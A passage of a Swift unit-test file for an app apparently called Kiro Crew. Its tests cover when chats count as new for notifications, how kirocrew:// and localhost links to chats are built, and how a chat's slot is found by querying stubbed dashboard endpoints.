        XCTAssertEqual(news(chat(.waiting, "1"), nil), [true, false], "a child or a job shows up only when it waits")
        XCTAssertEqual(news(chat(.waiting, "1"), (.waiting, "1")), [false, false])
        XCTAssertEqual(news(chat(.waiting, "1"), (.waiting, "")), [false, false], "the same wait, now known better")
        XCTAssertEqual(news(chat(.waiting, "2"), (.waiting, "1")), [true, false])
        XCTAssertEqual(news(chat(.waiting, "form"), (.waiting, "1")), [true, false], "one that is answered in Kiro Crew is new as well")
        XCTAssertEqual(news(chat(.idle), (.running, ""), ended: true), [false, true])
        XCTAssertEqual(news(chat(.idle), (.running, "")), [false, false], "stopped, not finished")
        XCTAssertEqual(news(chat(.idle), (.idle, ""), ended: true), [false, true], "a turn too short to be seen")
        XCTAssertEqual(news(chat(.idle, parent: "b"), (.running, ""), ended: true), [false, false])
        XCTAssertEqual(news(chat(.running), (.idle, "")), [false, false])
    }

    func testLinks() {
        let there = CrewRef(id: "box", name: "Box")
        XCTAssertEqual(CrewWatcher.links(slot: "chat-1-17", crew: .local, port: 5476).app?.absoluteString, "kirocrew://chat?sid=chat-1-17")
        XCTAssertEqual(CrewWatcher.links(slot: "chat-1-17", crew: there, port: 5476).app?.absoluteString, "kirocrew://chat?crew=box&sid=chat-1-17")
        XCTAssertEqual(CrewWatcher.links(slot: "chat-1-17", crew: there, port: 5476).page?.absoluteString, "http://localhost:5476/chat?crew=box&crewSid=chat-1-17")
        XCTAssertEqual(CrewWatcher.links(slot: "a&b=c", crew: .local, port: 5476).app?.absoluteString, "kirocrew://")
        XCTAssertEqual(CrewWatcher.links(slot: nil, crew: .local, port: 1).page?.absoluteString, "http://localhost:1/")
    }

    func testTheKeyOfAChatIsFoundByAskingTheDashboard() {
        serve(["/api/chat/slots": [["key": "chat-1", "title": "Other"], ["key": "chat-2", "title": "Mine"], ["key": "chat-3", "title": "Mine"]],
               "/api/chat/slots/chat-1": ["crew_chat_id": "chat_x"], "/api/chat/slots/chat-2": ["crew_chat_id": "chat_y"],
               "/api/chat/slots/chat-3": ["crew_chat_id": "chat_z"]])
        let mine = CrewChat(crew: .local, key: "chat_z", title: "Mine", state: .idle)
        XCTAssertEqual(CrewLocal(gateway).slot(for: mine), "chat-3")
        XCTAssertFalse(stub.requests.contains { $0.route == "/api/chat/slots/chat-1" }, "those with the same title are asked first")
    }
}
